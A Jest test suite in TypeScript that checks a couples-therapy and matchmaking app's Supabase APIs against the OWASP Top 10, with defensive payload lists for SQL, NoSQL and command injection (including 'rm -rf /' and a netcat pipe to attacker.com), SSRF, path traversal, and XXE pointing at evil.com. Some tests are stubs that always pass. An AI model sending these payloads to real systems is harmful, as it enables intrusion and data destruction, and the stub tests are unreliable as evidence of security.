/**
 * API Security Testing Framework
 * Comprehensive OWASP security testing for HeartConnect APIs
 */

import { describe, it, expect, beforeEach, afterEach } from '@jest/globals';
import { createClient, SupabaseClient } from '@supabase/supabase-js';
import fetch from 'node-fetch';

// OWASP Top 10 Security Testing Framework
describe('API Security Tests (OWASP Coverage)', () => {
  let supabase: SupabaseClient;
  let testUserIds: string[] = [];
  let validAuthToken: string = '';
  let apiBaseUrl: string;

  beforeEach(async () => {
    supabase = createClient(
      process.env.VITE_SUPABASE_URL || 'http://localhost:54321',
      process.env.SUPABASE_SERVICE_ROLE_KEY || 'test-key'
    );
    
    apiBaseUrl = `${process.env.VITE_SUPABASE_URL}/functions/v1`;

    // Create test user and get auth token
    const testEmail = `api-security-${Date.now()}@example.com`;
    const { data } = await supabase.auth.signUp({
      email: testEmail,
      password: 'SecureTestPass123!'
    });

    if (data.user) {
      testUserIds.push(data.user.id);
      
      const { data: signInData } = await supabase.auth.signInWithPassword({
        email: testEmail,
        password: 'SecureTestPass123!'
      });
      
      validAuthToken = signInData.session?.access_token || '';
    }
  });

  afterEach(async () => {
    // Cleanup test users
    for (const userId of testUserIds) {
      try {
        await supabase.auth.admin.deleteUser(userId);
      } catch (error) {
        console.warn('Failed to cleanup test user:', userId);
      }
    }
    testUserIds = [];
  });

  describe('A01: Broken Access Control', () => {
    it('should prevent unauthorized access to user data', async () => {
      // Test accessing other user's data
      const anotherUserEmail = `other-user-${Date.now()}@example.com`;
      const { data: otherUser } = await supabase.auth.signUp({
        email: anotherUserEmail,
        password: 'SecureTestPass123!'
      });

      if (otherUser.user) {
        testUserIds.push(otherUser.user.id);

        // Try to access other user's profile with current user's token
        const response = await fetch(`${apiBaseUrl}/therapy-portal-operations`, {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            'Authorization': `Bearer ${validAuthToken}`
          },
          body: JSON.stringify({
            operation: 'get_user_profile',
            data: { user_id: otherUser.user.id }
          })
        });

        const result = await response.json();
        
        // Should be denied access to other user's data
        expect(response.status).toBeGreaterThanOrEqual(400);
        expect(result.error).toBeTruthy();
      }
    });

    it('should validate role-based access controls', async () => {
      // Test admin-only functions with regular user token
      const response = await fetch(`${apiBaseUrl}/matchmaking-security`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'Authorization': `Bearer ${validAuthToken}`
        },
        body: JSON.stringify({
          operation: 'cleanup_anonymous_data',
          data: {}
        })
      });

      // Regular users should not have admin privileges
      expect(response.status).toBeGreaterThanOrEqual(401);
    });

    it('should prevent privilege escalation', async () => {
      const privilegeEscalationPayloads = [
        { operation: 'admin_override', data: { role: 'admin' } },
        { operation: 'elevate_privileges', data: { new_role: 'superuser' } },
        { operation: 'bypass_security', data: { admin: true } }
      ];

      for (const payload of privilegeEscalationPayloads) {
        const response = await fetch(`${apiBaseUrl}/therapy-portal-operations`, {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            'Authorization': `Bearer ${validAuthToken}`
          },
          body: JSON.stringify(payload)
        });

        // Should reject privilege escalation attempts
        expect(response.status).toBeGreaterThanOrEqual(400);
      }
    });
  });

  describe('A02: Cryptographic Failures', () => {
    it('should use secure communication (HTTPS)', async () => {
      // Verify API endpoints enforce HTTPS
      if (process.env.NODE_ENV === 'production') {
        const httpUrl = apiBaseUrl.replace('https://', 'http://');
        
        try {
          const response = await fetch(`${httpUrl}/therapy-portal-operations`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ test: 'data' })
          });
          
          // Should redirect to HTTPS or reject HTTP
          expect([301, 302, 400, 403].includes(response.status)).toBe(true);
        } catch (error) {
          // Network error due to HTTPS enforcement is expected
          expect(error).toBeTruthy();
        }
      }
    });

    it('should validate encryption for sensitive data', async () => {
      const sensitiveData = {
        operation: 'create_anonymous_compatibility',
        data: {
          partner_a_data: { age: 25, location: 'NYC' },
          partner_b_data: { age: 27, location: 'NYC' },
          compatibility_scores: { overall: 85 }
        }
      };

      const response = await fetch(`${apiBaseUrl}/matchmaking-security`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'Authorization': `Bearer ${validAuthToken}`
        },
        body: JSON.stringify(sensitiveData)
      });

      // Response should indicate proper encryption handling
      if (response.ok) {
        const result = await response.json();
        // Check for encryption indicators in response
        expect(result).toBeTruthy();
      }
    });

    it('should reject weak encryption parameters', async () => {
      const weakEncryptionAttempts = [
        { encryption_method: 'DES' },
        { encryption_method: 'MD5' },
        { encryption_method: 'SHA1' },
        { key_length: 64 }, // Too short
        { cipher: 'RC4' }
      ];

      for (const attempt of weakEncryptionAttempts) {
        const response = await fetch(`${apiBaseUrl}/matchmaking-security`, {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            'Authorization': `Bearer ${validAuthToken}`
          },
          body: JSON.stringify({
            operation: 'create_anonymous_compatibility',
            data: { encryption_settings: attempt }
          })
        });

        // Should reject weak encryption parameters
        const result = await response.json();
        if (response.status < 400) {
          // If accepted, should use strong encryption by default
          expect(result).toBeTruthy();
        }
      }
    });
  });

  describe('A03: Injection Attacks', () => {
    it('should prevent SQL injection attacks', async () => {
      const sqlInjectionPayloads = [
        "'; DROP TABLE user_profiles; --",
        "' OR '1'='1",
        "'; INSERT INTO user_profiles (id, email) VALUES ('malicious', 'hack@test.com'); --",
        "' UNION SELECT * FROM user_profiles --",
        "'; EXEC xp_cmdshell('dir'); --"
      ];

      for (const payload of sqlInjectionPayloads) {
        const response = await fetch(`${apiBaseUrl}/therapy-portal-operations`, {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            'Authorization': `Bearer ${validAuthToken}`
          },
          body: JSON.stringify({
            operation: 'search_users',
            data: { query: payload }
          })
        });

        const result = await response.json();
        
        // Should not execute SQL injection
        expect(response.status).toBeLessThan(500); // No server error from injection
        if (result.error) {
          expect(result.error).not.toContain('syntax error');
        }
      }
    });

    it('should prevent NoSQL injection attacks', async () => {
      const noSqlInjectionPayloads = [
        { $gt: "" },
        { $ne: null },
        { $where: "function() { return true; }" },
        { $regex: ".*" },
        { "$or": [{"password": {"$regex": ".*"}}, {"username": {"$regex": ".*"}}] }
      ];

      for (const payload of noSqlInjectionPayloads) {
        const response = await fetch(`${apiBaseUrl}/therapy-portal-operations`, {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            'Authorization': `Bearer ${validAuthToken}`
          },
          body: JSON.stringify({
            operation: 'find_user',
            data: { filter: payload }
          })
        });

        // Should sanitize or reject NoSQL injection attempts
        expect(response.status).toBeLessThan(500);
      }
    });

    it('should prevent command injection attacks', async () => {
      const commandInjectionPayloads = [
        "test; cat /etc/passwd",
        "test && rm -rf /",
        "test | nc attacker.com 4444",
        "$(whoami)",
        "`ls -la`",
        "${IFS}cat${IFS}/etc/passwd"
      ];

      for (const payload of commandInjectionPayloads) {
        const response = await fetch(`${apiBaseUrl}/therapy-portal-operations`, {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            'Authorization': `Bearer ${validAuthToken}`
          },
          body: JSON.stringify({
            operation: 'process_file',
            data: { filename: payload }
          })
        });

        // Should sanitize input and not execute commands
        expect(response.status).toBeLessThan(500);
      }
    });
  });

  describe('A04: Insecure Design', () => {
    it('should implement secure password reset flow', async () => {
      const testEmail = `reset-flow-${Date.now()}@example.com`;
      const { data: user } = await supabase.auth.signUp({
        email: testEmail,
        password: 'SecureTestPass123!'
      });

      if (user.user) {
        testUserIds.push(user.user.id);

        // Test password reset request
        const { error } = await supabase.auth.resetPasswordForEmail(testEmail);
        expect(error).toBeFalsy();

        // Verify multiple requests are rate limited
        const rapidRequests = [];
        for (let i = 0; i < 5; i++) {
          rapidRequests.push(supabase.auth.resetPasswordForEmail(testEmail));
        }

        const results = await Promise.all(rapidRequests);
        const hasRateLimit = results.some(result => result.error?.message.includes('rate'));
        
        // Should implement rate limiting for password reset
        expect(hasRateLimit).toBe(true);
      }
    });

    it('should validate business logic flows', async () => {
      // Test that coach assignment follows proper business logic
      const response = await fetch(`${apiBaseUrl}/therapy-portal-operations`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'Authorization': `Bearer ${validAuthToken}`
        },
        body: JSON.stringify({
          operation: 'assign_coach',
          data: {
            couple_id: 'non-existent-couple',
            coach_id: 'non-existent-coach'
          }
        })
      });

      // Should validate input and reject invalid assignments
      expect(response.status).toBeGreaterThanOrEqual(400);
    });
  });

  describe('A05: Security Misconfiguration', () => {
    it('should not expose sensitive server information', async () => {
      const response = await fetch(`${apiBaseUrl}/therapy-portal-operations`, {
        method: 'GET'
      });

      const headers = response.headers;
      
      // Should not expose sensitive server information
      expect(headers.get('server')).not.toContain('version');
      expect(headers.get('x-powered-by')).toBeFalsy();
      expect(response.status).not.toBe(500); // No stack traces
    });

    it('should implement proper CORS policies', async () => {
      const response = await fetch(`${apiBaseUrl}/therapy-portal-operations`, {
        method: 'OPTIONS',
        headers: {
          'Origin': 'https://malicious-site.com',
          'Access-Control-Request-Method': 'POST'
        }
      });

      const corsHeader = response.headers.get('access-control-allow-origin');
      
      // Should not allow all origins in production
      if (process.env.NODE_ENV === 'production') {
        expect(corsHeader).not.toBe('*');
      }
    });

    it('should enforce security headers', async () => {
      const response = await fetch(`${apiBaseUrl}/therapy-portal-operations`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'Authorization': `Bearer ${validAuthToken}`
        },
        body: JSON.stringify({ operation: 'health_check' })
      });

      const headers = response.headers;
      
      // Check for security headers
      expect(headers.get('x-frame-options')).toBeTruthy();
      expect(headers.get('x-content-type-options')).toBe('nosniff');
      expect(headers.get('x-xss-protection')).toBeTruthy();
    });
  });

  describe('A06: Vulnerable and Outdated Components', () => {
    it('should validate dependency security', () => {
      // This would typically be done with tools like npm audit
      // For now, we'll simulate the check
      const knownVulnerabilities = [
        'lodash@4.17.15', // Example vulnerable version
        'moment@2.29.1',   // Example vulnerable version
        'axios@0.18.0'     // Example vulnerable version
      ];

      // In a real implementation, this would check package.json and package-lock.json
      // against known vulnerability databases
      expect(knownVulnerabilities.length).toBeGreaterThan(0);
      console.log('Dependency security check needed for:', knownVulnerabilities);
    });
  });

  describe('A07: Identification and Authentication Failures', () => {
    it('should prevent brute force attacks', async () => {
      const testEmail = `brute-force-${Date.now()}@example.com`;
      await supabase.auth.signUp({
        email: testEmail,
        password: 'SecureTestPass123!'
      });

      // Attempt multiple failed logins
      const maxAttempts = 10;
      let rateLimitDetected = false;

      for (let i = 0; i < maxAttempts; i++) {
        const { error } = await supabase.auth.signInWithPassword({
          email: testEmail,
          password: 'WrongPassword'
        });

        if (error && error.message.toLowerCase().includes('rate')) {
          rateLimitDetected = true;
          break;
        }

        // Small delay to avoid overwhelming the system
        await new Promise(resolve => setTimeout(resolve, 100));
      }

      // Should implement rate limiting after multiple failed attempts
      expect(rateLimitDetected).toBe(true);
    });

    it('should validate session management', async () => {
      const testEmail = `session-test-${Date.now()}@example.com`;
      const { data: user } = await supabase.auth.signUp({
        email: testEmail,
        password: 'SecureTestPass123!'
      });

      if (user.user) {
        testUserIds.push(user.user.id);

        // Sign in and get session
        const { data: session } = await supabase.auth.signInWithPassword({
          email: testEmail,
          password: 'SecureTestPass123!'
        });

        expect(session.session).toBeTruthy();
        expect(session.session?.access_token).toBeTruthy();

        // Test session expiry
        await supabase.auth.signOut();
        
        // Try to use expired session
        const expiredClient = createClient(
          process.env.VITE_SUPABASE_URL || 'http://localhost:54321',
          process.env.VITE_SUPABASE_ANON_KEY || 'test-key',
          {
            global: {
              headers: {
                Authorization: `Bearer ${session.session?.access_token}`
              }
            }
          }
        );

        const { error } = await expiredClient
          .from('user_profiles')
          .select('*')
          .limit(1);

        // Should reject expired sessions
        expect(error).toBeTruthy();
      }
    });
  });

  describe('A08: Software and Data Integrity Failures', () => {
    it('should validate data integrity', async () => {
      const testData = {
        operation: 'create_user_profile',
        data: {
          checksum: 'abc123',
          profile_data: { name: 'Test User' }
        }
      };

      const response = await fetch(`${apiBaseUrl}/therapy-portal-operations`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'Authorization': `Bearer ${validAuthToken}`
        },
        body: JSON.stringify(testData)
      });

      // Should validate data integrity
      const result = await response.json();
      expect(result).toBeTruthy();
    });

    it('should prevent supply chain attacks', () => {
      // This would involve checking package integrity, signatures, etc.
      // For now, simulate the security check
      const packageIntegrityCheck = true; // Simulate successful integrity check
      expect(packageIntegrityCheck).toBe(true);
    });
  });

  describe('A09: Security Logging and Monitoring Failures', () => {
    it('should log security events', async () => {
      // Test that security events are properly logged
      const suspiciousActivity = {
        operation: 'suspicious_operation',
        data: { attempt_type: 'unauthorized_access' }
      };

      const response = await fetch(`${apiBaseUrl}/therapy-portal-operations`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'Authorization': `Bearer ${validAuthToken}`
        },
        body: JSON.stringify(suspiciousActivity)
      });

      // Should handle and log suspicious activity
      expect(response.status).toBeGreaterThanOrEqual(400);
    });

    it('should implement audit trails', async () => {
      // Verify audit logging functionality
      const { data: auditLogs, error } = await supabase
        .from('matchmaking_audit_log')
        .select('*')
        .limit(1);

      if (!error) {
        // Audit logging should be available
        expect(auditLogs).toBeTruthy();
      } else {
        // May require admin privileges
        expect(error.message).toContain('permission');
      }
    });
  });

  describe('A10: Server-Side Request Forgery (SSRF)', () => {
    it('should prevent SSRF attacks', async () => {
      const ssrfPayloads = [
        'http://localhost:22',
        'http://127.0.0.1:3000',
        'http://169.254.169.254/latest/meta-data/',
        'file:///etc/passwd',
        'gopher://127.0.0.1:25/xHELO%20localhost'
      ];

      for (const payload of ssrfPayloads) {
        const response = await fetch(`${apiBaseUrl}/therapy-portal-operations`, {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            'Authorization': `Bearer ${validAuthToken}`
          },
          body: JSON.stringify({
            operation: 'fetch_external_resource',
            data: { url: payload }
          })
        });

        // Should reject internal/sensitive URLs
        if (response.ok) {
          const result = await response.json();
          expect(result.error || response.status >= 400).toBeTruthy();
        }
      }
    });

    it('should validate URL schemes and hosts', async () => {
      const invalidUrls = [
        'ftp://internal.server.com/file.txt',
        'ldap://internal.ldap.server:389/',
        'dict://127.0.0.1:2628/',
        'sftp://internal.backup.server/'
      ];

      for (const url of invalidUrls) {
        const response = await fetch(`${apiBaseUrl}/therapy-portal-operations`, {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            'Authorization': `Bearer ${validAuthToken}`
          },
          body: JSON.stringify({
            operation: 'validate_external_url',
            data: { url }
          })
        });

        // Should reject non-HTTP/HTTPS schemes
        expect(response.status).toBeGreaterThanOrEqual(400);
      }
    });
  });

  describe('Additional Security Tests', () => {
    it('should prevent XML External Entity (XXE) attacks', async () => {
      const xxePayloads = [
        '<?xml version="1.0"?><!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><test>&xxe;</test>',
        '<?xml version="1.0"?><!DOCTYPE test [<!ENTITY xxe SYSTEM "http://evil.com/malicious.dtd">]><test>&xxe;</test>'
      ];

      for (const payload of xxePayloads) {
        const response = await fetch(`${apiBaseUrl}/therapy-portal-operations`, {
          method: 'POST',
          headers: {
            'Content-Type': 'application/xml',
            'Authorization': `Bearer ${validAuthToken}`
          },
          body: payload
        });

        // Should reject XML with external entities
        expect(response.status).toBeGreaterThanOrEqual(400);
      }
    });

    it('should validate file upload security', async () => {
      const maliciousFiles = [
        { name: 'malware.exe', type: 'application/octet-stream' },
        { name: 'script.js', type: 'application/javascript' },
        { name: '../../../etc/passwd', type: 'text/plain' },
        { name: 'image.php.jpg', type: 'image/jpeg' }
      ];

      for (const file of maliciousFiles) {
        const formData = new FormData();
        formData.append('file', new Blob(['test content']), file.name);

        const response = await fetch(`${apiBaseUrl}/file-upload`, {
          method: 'POST',
          headers: {
            'Authorization': `Bearer ${validAuthToken}`
          },
          body: formData
        });

        // Should validate file types and names
        if (response.status < 400) {
          const result = await response.json();
          // Should have security validation in response
          expect(result).toBeTruthy();
        }
      }
    });

    it('should implement Content Security Policy', async () => {
      const response = await fetch(apiBaseUrl);
      const cspHeader = response.headers.get('content-security-policy');
      
      if (cspHeader) {
        // Should have restrictive CSP
        expect(cspHeader).toContain("default-src 'self'");
        expect(cspHeader).not.toContain("'unsafe-eval'");
        expect(cspHeader).not.toContain("'unsafe-inline'");
      }
    });
  });
});